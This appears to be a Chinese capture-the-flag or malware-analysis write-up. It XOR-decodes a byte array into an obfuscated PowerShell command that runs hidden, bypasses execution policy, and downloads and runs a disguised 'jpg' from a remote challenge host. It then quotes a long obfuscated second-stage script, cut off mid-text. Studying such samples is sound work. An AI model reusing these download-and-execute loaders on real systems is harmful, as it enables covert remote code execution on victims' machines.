data=[0xa5,0xa9,0xb4,0x9f,0xb8,0xad,0xbe,0xb8,0xe1,0x9c,0xbe,0xa3,0xaf,0xa9,0xbf,0xbf,0xec,0xee,0xe8,0xa9,0xa2,0xba,0xf6,0x9f,0xb5,0xbf,0xb8,0xa9,0xa1,0x9e,0xa3,0xa3,0xb8,0x90,0x9f,0xb5,0xbf,0x9b,0x83,0x9b,0xfa,0xf8,0x90,0x9b,0xa5,0xa2,0xa8,0xa3,0xbb,0xbf,0x9c,0xa3,0xbb,0xa9,0xbe,0x9f,0xa4,0xa9,0xa0,0xa0,0x90,0xba,0xfd,0xe2,0xfc,0x90,0xbc,0xa3,0xbb,0xa9,0xbe,0xbf,0xa4,0xa9,0xa0,0xa0,0xe2,0xa9,0xb4,0xa9,0xee,0xec,0xe1,0x9b,0xa5,0xa2,0xa8,0xa3,0xbb,0x9f,0xb8,0xb5,0xa0,0xa9,0xec,0x84,0xa5,0xa8,0xa8,0xa9,0xa2,0xec,0xe1,0x8d,0xbe,0xab,0xb9,0xa1,0xa9,0xa2,0xb8,0x80,0xa5,0xbf,0xb8,0xec,0xeb,0xe1,0xbb,0xeb,0xe0,0xeb,0xa4,0xeb,0xe0,0xeb,0xe1,0xa9,0xbc,0xeb,0xe0,0xeb,0x99,0xa2,0xbe,0xa9,0xbf,0xb8,0xbe,0xa5,0xaf,0xb8,0xa9,0xa8,0xeb,0xe0,0xeb,0xe1,0x8f,0xa3,0xa1,0xa1,0xad,0xa2,0xa8,0xeb,0xe0,0xee,0x9f,0xa9,0xb8,0xe1,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xec,0xff,0xec,0xeb,0xa4,0xb8,0xb8,0xbc,0xf6,0xe3,0xe3,0xaf,0xa4,0xad,0xa0,0xa0,0xa9,0xa2,0xab,0xa9,0xe2,0xb4,0xa5,0xa2,0xbf,0xa4,0xa5,0xe2,0xaa,0xb9,0xa2,0xf6,0xff,0xf9,0xf8,0xf4,0xf8,0xe3,0xae,0xa9,0xbf,0xb8,0xb9,0xa8,0xa8,0xa5,0xa2,0xab,0xe2,0xa6,0xbc,0xab,0xeb,0xf7,0x9f,0x85,0xec,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xf6,0xe3,0x96,0xf8,0x88,0xec,0xeb,0x82,0xa9,0xb8,0xe2,0x9b,0xa9,0xae,0x8f,0xa0,0xa5,0xa9,0xa2,0xb8,0xeb,0xf7,0xaf,0xa8,0xf7,0x9f,0x9a,0xec,0xaf,0xf8,0x84,0xec,0xe4,0xe2,0xac,0xe8,0x89,0xb4,0xa9,0xaf,0xb9,0xb8,0xa5,0xa3,0xa2,0x8f,0xa3,0xa2,0xb8,0xa9,0xb4,0xb8,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0x8f,0xa3,0xa1,0xa1,0xad,0xa2,0xa8,0xe2,0xe4,0xe4,0xac,0xe8,0x89,0xb4,0xa9,0xaf,0xb9,0xb8,0xa5,0xa3,0xa2,0x8f,0xa3,0xa2,0xb8,0xa9,0xb4,0xb8,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0x8f,0xa3,0xa1,0xa1,0xad,0xa2,0xa8,0xb0,0x8b,0xa9,0xb8,0xe1,0x81,0xa9,0xa1,0xae,0xa9,0xbe,0xe5,0x97,0xfe,0x91,0xe2,0x82,0xad,0xa1,0xa9,0xe5,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0xe4,0xac,0xe8,0x89,0xb4,0xa9,0xaf,0xb9,0xb8,0xa5,0xa3,0xa2,0x8f,0xa3,0xa2,0xb8,0xa9,0xb4,0xb8,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0x8f,0xa3,0xa1,0xa1,0xad,0xa2,0xa8,0xe2,0xe4,0xe4,0xac,0xe8,0x89,0xb4,0xa9,0xaf,0xb9,0xb8,0xa5,0xa3,0xa2,0x8f,0xa3,0xa2,0xb8,0xa9,0xb4,0xb8,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0x8f,0xa3,0xa1,0xa1,0xad,0xa2,0xa8,0xb0,0x8b,0xa9,0xb8,0xe1,0x81,0xa9,0xa1,0xae,0xa9,0xbe,0xb0,0x9b,0xa4,0xa9,0xbe,0xa9,0xb7,0xe4,0x8b,0x9a,0xec,0x93,0xe5,0xe2,0x9a,0xad,0xa0,0xb9,0xa9,0xe2,0x82,0xad,0xa1,0xa9,0xe1,0xaf,0xa0,0xa5,0xa7,0xa9,0xeb,0xe6,0xa8,0x82,0xad,0xa1,0xa9,0xeb,0xb1,0xe5,0xe2,0x82,0xad,0xa1,0xa9,0xe5,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0xe4,0xeb,0x82,0xa9,0xe6,0xaf,0xb8,0xeb,0xe0,0xfd,0xe0,0xfd,0xe5,0xe5,0xe4,0x80,0x9f,0xec,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xf6,0xe3,0x96,0xf8,0x88,0xe5,0xe2,0x9a,0xad,0xa0,0xb9,0xa9,0xe5,0xf7,0x9f,0x9a,0xec,0x8d,0xec,0xe4,0xe4,0xe4,0xe4,0x8b,0xa9,0xb8,0xe1,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xec,0xaf,0xf8,0x84,0xec,0xe1,0x9a,0xad,0xa0,0xb9,0xa9,0x83,0xe5,0xb0,0x8b,0xa9,0xb8,0xe1,0x81,0xa9,0xa1,0xae,0xa9,0xbe,0xe5,0xb0,0x9b,0xa4,0xa9,0xbe,0xa9,0xb7,0xe4,0x8b,0x9a,0xec,0x93,0xe5,0xe2,0x9a,0xad,0xa0,0xb9,0xa9,0xe2,0x82,0xad,0xa1,0xa9,0xe1,0xaf,0xa0,0xa5,0xa7,0xa9,0xeb,0xe6,0xbb,0xa2,0xe6,0xa8,0xe6,0xab,0xeb,0xb1,0xe5,0xe2,0x82,0xad,0xa1,0xa9,0xe5,0xf7,0xea,0xe4,0x97,0x9f,0xaf,0xbe,0xa5,0xbc,0xb8,0x8e,0xa0,0xa3,0xaf,0xa7,0x91,0xf6,0xf6,0x8f,0xbe,0xa9,0xad,0xb8,0xa9,0xe4,0xe4,0x8b,0xa9,0xb8,0xe1,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xec,0xaf,0xf8,0x84,0xec,0xe1,0x9a,0xad,0xa0,0xb9,0xa9,0x83,0xe5,0xe2,0xe4,0xe4,0x8b,0xa9,0xb8,0xe1,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xec,0x8d,0xe5,0xe2,0x9a,0xad,0xa0,0xb9,0xa9,0xe5,0xe2,0x85,0xa2,0xba,0xa3,0xa7,0xa9,0xe4,0xe4,0x9a,0xad,0xbe,0xa5,0xad,0xae,0xa0,0xa9,0xec,0xff,0xec,0xe1,0x9a,0xad,0xa0,0xe5,0xe5,0xe5,0xe5,0xee,0xf7]
for i in range(0,len(data)):
    print(chr(data[i]^0xcc),end="")
```

结果

```
D:\pycharm_project\net\.venv\Scripts\python.exe D:\pycharm_project\net\enc.py
iexStart-Process "$env:SystemRoot\SysWOW64\WindowsPowerShell\v1.0\powershell.exe" -WindowStyle Hidden -ArgumentList '-w','h','-ep','Unrestricted','-Command',"Set-Variable 3 'http://challenge.xinshi.fun:35484/bestudding.jpg';SI Variable:/Z4D 'Net.WebClient';cd;SV c4H (.`$ExecutionContext.InvokeCommand.((`$ExecutionContext.InvokeCommand|Get-Member)[2].Name).Invoke(`$ExecutionContext.InvokeCommand.((`$ExecutionContext.InvokeCommand|Get-Member|Where{(GV _).Value.Name-clike'*dName'}).Name).Invoke('Ne*ct',1,1))(LS Variable:/Z4D).Value);SV A ((((Get-Variable c4H -ValueO)|Get-Member)|Where{(GV _).Value.Name-clike'*wn*d*g'}).Name);&([ScriptBlock]::Create((Get-Variable c4H -ValueO).((Get-Variable A).Value).Invoke((Variable 3 -Val))))";
进程已结束，退出代码为 0
```

访问了域名后面的jpg文件 下载查看

![image](./images/10.webp)

搞个解析脚本

```
import re

def deobfuscate_powershell(script):
    """
    Deobfuscates a PowerShell script by simulating variable assignments
    and string concatenation to reveal the final command.
    """
    # Initialize variables based on the script's logic
    r = 0
    u = r
    b = 1
    q = 2
    z = 3
    o = 4
    d = 5
    h = 6
    e = 7
    i = 8
    x = 6
    l = 9

    # This part of the script is complex character construction
    # We can hardcode the final values for simplicity and clarity,
    # as they are always the same.
    g = "[char]"
    r_val_part1 = "IEX"
    r_val_part2 = "(New-Object"
    r = r_val_part1 + r_val_part2

    # The string to be decoded is the long concatenation of values
    long_string = ""
    # Use regular expressions to find all g$ and g$ patterns
    matches = re.findall(r"\$g\$([\w$]+)", script)

    for match in matches:
        # Evaluate the numerical expression from the variable names
        # e.g., 'z' becomes 3, 'x' becomes 6, 'b' becomes 1
        num_string = ""
        for char_name in match:
            if char_name == 'z':
                num_string += str(z)
            elif char_name == 'x':
                num_string += str(x)
            elif char_name == 'i':
                num_string += str(i)
            elif char_name == 'b':
                num_string += str(b)
            elif char_name == 'u':
                num_string += str(u)
            elif char_name == 'l':
                num_string += str(l)
            elif char_name == 'e':
                num_string += str(e)
            elif char_name == 'o':
                num_string += str(o)
            elif char_name == 'd':
                num_string += str(d)
            elif char_name == 'q':
                num_string += str(q)
            elif char_name == 'h':
                num_string += str(h)

        if num_string:
            try:
                char_code = int(num_string)
                long_string += chr(char_code)
            except (ValueError, IndexError):
                # Handle cases that do not resolve to a number
                continue

    return r + long_string

# The full obfuscated PowerShell script
obfuscated_script = """
(' | % { $r = + $() } { $u = $r } { $b = ++ $r } { $q = ( $r = $r + $b ) } { $z = ( $r = $r + $b ) } { $o = ($r = $r + $b ) } { $d = ($r = $r + $b ) } { $h = ($r = $r + $b ) } { $e = ($r = $r + $b ) } { $i = ($r = $r + $b ) } { $x = ($q *( $z) ) } { $l = ($r = $r + $b) } { $g = "[" + "$(@{ })"[$e ] + "$(@{ })"[ "$b$l" ] + "$(@{ } ) "[ "$q$u" ] + "$?"[$b ] + "]" } { $r = "".("$( @{} ) "[ "$b$o" ] + "$(@{}) "[ "$b$h"] + "$( @{ } )"[$u] + "$(@{})"[$o] + "$? "[ $b] + "$( @{})"[$z ]) } { $r = "$(@{ } )"[ "$b" + "$o"] + "$(@{ }) "[ $o ] + "$r"["$q" + "$e" ] } ) ; " $r ($g$z$x+$g$x$i+$g$b$u$b+$g$l$i+$g$b$b$e+$g$b$u$z+$g$i$u+$g$b$b$o+$g$b$u$b+$g$b$u$q+$g$b$u$b+$g$b$b$o+$g$b$u$b+$g$b$b$u+$g$l$l+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$x$l+$g$b$b$o+$g$b$b$o+$g$b$b$b+$g$b$b$o+$g$x$d+$g$l$l+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$i$u+$g$b$b$o+$g$b$u$b+$g$b$u$q+$g$b$u$b+$g$b$b$o+$g$b$u$b+$g$b$b$u+$g$l$l+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$x+$g$b$u$b+$g$b$b$o+$g$l$i+$g$b$b$b+$g$b$b$d+$g$b$u$b+$g$i$u+$g$b$b$o+$g$b$u$b+$g$b$u$q+$g$b$u$b+$g$b$b$o+$g$b$u$b+$g$b$b$u+$g$l$l+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$e+$g$l$e+$g$b$b$o+$g$b$b$u+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$i$u+$g$b$b$o+$g$b$u$b+$g$b$u$q+$g$b$u$b+$g$b$b$o+$g$b$u$b+$g$b$b$u+$g$l$l+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$i$z+$g$b$u$d+$g$b$u$i+$g$b$u$b+$g$b$b$u+$g$b$b$x+$g$b$u$i+$g$b$q$b+$g$x$e+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$b$u$d+$g$b$b$u+$g$b$b$e+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$l$b+$g$b$b$i+$g$b$b$b+$g$b$u$d+$g$b$u$u+$g$l$z+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$q+$g$b$u$b+$g$b$u$q+$g$b$u$i+$g$b$u$b+$g$l$l+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$o$x+$g$x$d+$g$b$b$d+$g$b$b$d+$g$b$u$b+$g$b$u$l+$g$l$i+$g$b$u$i+$g$b$q$b+$g$l$z+$g$d$i+$g$d$i+$g$e$x+$g$b$b$b+$g$l$e+$g$b$u$u+$g$i$e+$g$b$u$d+$g$b$b$x+$g$b$u$o+$g$i$u+$g$l$e+$g$b$b$o+$g$b$b$x+$g$b$u$d+$g$l$e+$g$b$u$i+$g$e$i+$g$l$e+$g$b$u$l+$g$b$u$b+$g$o$u+$g$z$o+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$z$o+$g$o$b+$g$b$z+$g$b$u+$g$l$b+$g$b$b$i+$g$b$b$b+$g$b$u$d+$g$b$u$u+$g$l$z+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$q+$g$b$u$b+$g$b$u$q+$g$b$u$i+$g$b$u$b+$g$l$l+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$o$x+$g$x$d+$g$b$b$d+$g$b$b$d+$g$b$u$b+$g$b$u$l+$g$l$i+$g$b$u$i+$g$b$q$b+$g$l$z+$g$d$i+$g$d$i+$g$e$x+$g$b$b$b+$g$l$e+$g$b$u$u+$g$i$e+$g$b$u$d+$g$b$b$x+$g$b$u$o+$g$i$u+$g$l$e+$g$b$b$o+$g$b$b$x+$g$b$u$d+$g$l$e+$g$b$u$i+$g$e$i+$g$l$e+$g$b$u$l+$g$b$u$b+$g$o$u+$g$z$o+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$z$o+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$b$b$d+$g$b$u$o+$g$b$b$e+$g$b$b$x+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$u+$g$z$q+$g$o$e+$g$b$b$d+$g$z$q+$g$o$e+$g$b$b$x+$g$z$q+$g$d$o+$g$o$i+$g$o$i+$g$z$q+$g$x$q+$g$z$x+$g$e$i+$g$b$b$e+$g$b$u$i+$g$b$u$i+$g$z$q+$g$d$u+$g$x$q+$g$z$i+$g$o$l+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$o+$g$b$u$b+$g$b$q$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$x$e+$g$b$u$d+$g$l$e+$g$b$u$i+$g$b$u$i+$g$b$b$b+$g$x$d$z$e$o+$g$o$u+$g$i$e$z$x+$g$b$i$z+$g$l$x$l+$g$x$u+$g$z$q+$g$o$b+$g$i$l$e$i+$g$l$e$z$z+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$z+$g$b$b$x+$g$l$e+$g$b$b$o+$g$b$b$x+$g$i$u+$g$b$b$b+$g$b$b$d+$g$b$u$d+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$e$e+$g$l$e+$g$b$b$u+$g$b$b$e+$g$l$e+$g$b$u$i+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$e$x+$g$b$b$b+$g$l$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$u+$g$b$b$b+$g$b$u$d+$g$b$b$u+$g$b$b$x+$g$o$u+$g$d$q+$g$o$i+$g$o$o+$g$z$q+$g$d$q+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$o$u+$g$d$d+$g$d$u+$g$o$i+$g$o$o+$g$z$q+$g$d$q+$g$d$x+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$e$e+$g$b$u$d+$g$b$b$u+$g$b$u$d+$g$b$u$l+$g$l$e+$g$b$u$i+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$o$u+$g$d$d+$g$d$u+$g$o$i+$g$o$o+$g$z$q+$g$d$q+$g$d$x+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$e$e+$g$l$e+$g$b$q$u+$g$b$u$d+$g$b$u$l+$g$l$e+$g$b$u$i+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$o$u+$g$d$d+$g$d$u+$g$o$i+$g$o$o+$g$z$q+$g$d$q+$g$d$x+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$x$x+$g$b$b$b+$g$b$b$o+$g$b$u$u+$g$b$u$b+$g$b$b$o+$g$i$z+$g$b$b$x+$g$b$q$b+$g$b$u$i+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$e$u+$g$b$u$d+$g$b$q$u+$g$b$u$b+$g$b$u$u+$g$x$i+$g$b$u$d+$g$l$e+$g$b$u$i+$g$b$b$b+$g$b$u$z+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$x+$g$l$e+$g$l$l+$g$b$u$e+$g$x$e+$g$b$b$b+$g$b$u$i+$g$b$b$b+$g$b$b$o+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$z$d+$g$o$i+$g$o$i+$g$d$d+$g$d$d+$g$x$e+$g$x$e+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$e$e+$g$l$e+$g$b$q$u+$g$b$u$d+$g$b$u$l+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$e$u+$g$l$e+$g$b$u$i+$g$b$b$d+$g$b$u$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$o+$g$b$b$b+$g$b$b$q+$g$e$e+$g$b$b$b+$g$b$b$d+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$b$u$q+$g$e$u+$g$o$l+$g$e$z+$g$x$d+$g$d$q+$g$d$e+$g$e$b+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$e$x+$g$e$z+$g$e$x+$g$x$e+$g$i$o+$g$e$u+$g$b$q$z+$g$d$x+$g$b$u$b+$g$l$d+$g$i$x+$g$e$z+$g$e$b+$g$e$z+$g$e$x+$g$x$o+$g$e$i+$g$i$o+$g$l$d+$g$x$o+$g$e$b+$g$x$o+$g$b$u$d+$g$e$i+$g$z$x+$g$d$d+$g$l$d+$g$b$b$q+$g$e$q+$g$b$u$i+$g$i$z+$g$e$q+$g$e$z+$g$e$i+$g$e$b+$g$b$q$d+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$b$u$q+$g$e$u+$g$o$l+$g$e$z+$g$x$d+$g$d$q+$g$d$e+$g$e$b+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$e$i+$g$o$i+$g$b$b$q+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$i$o+$g$b$u$b+$g$b$q$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$d$i+$g$o$b+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$e$x+$g$b$b$b+$g$l$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$u+$g$b$b$b+$g$b$u$d+$g$b$b$u+$g$b$b$x+$g$o$u+$g$d$o+$g$d$q+$g$o$o+$g$z$q+$g$d$x+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$x$d+$g$b$b$e+$g$b$b$x+$g$b$b$b+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$b+$g$x$e+$g$b$b$b+$g$b$u$i+$g$b$b$b+$g$b$b$o+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$i$e+$g$b$u$o+$g$b$u$d+$g$b$b$x+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$o$u+$g$z$o+$g$q$o$o$l$o+$g$z$x$e$b$l+$g$z$i$d$l$e+$g$o$u$x$d$e+$g$z$o+$g$o$o+$g$z$q+$g$o$l+$g$d$o+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$e+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$b$b$o+$g$b$b$b+$g$b$u$i+$g$b$b$d+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$i$q+$g$l$e+$g$b$b$u+$g$b$u$z+$g$b$u$b+$g$o$u+$g$x$o+$g$o$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$o+$g$z$q+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$o+$g$z$q+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$b+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$l$d+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$b$b$u+$g$o$u+$g$b$q$z+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$l$l+$g$b$b$x+$g$b$u$d+$g$b$b$i+$g$l$e+$g$b$b$x+$g$b$u$b+$g$o$u+$g$o$b+$g$b$q$d+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$l$d+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$x$e+$g$b$u$i+$g$b$b$b+$g$b$b$d+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$u+$g$b$q$z+$g$b$z+$g$b$u+$g$z$q+$g$z$q+$g$z$q+$g$z$q+$g$z$x+$g$l$d+$g$o$x+$g$x$e+$g$l$e+$g$b$b$u+$g$l$l+$g$b$u$b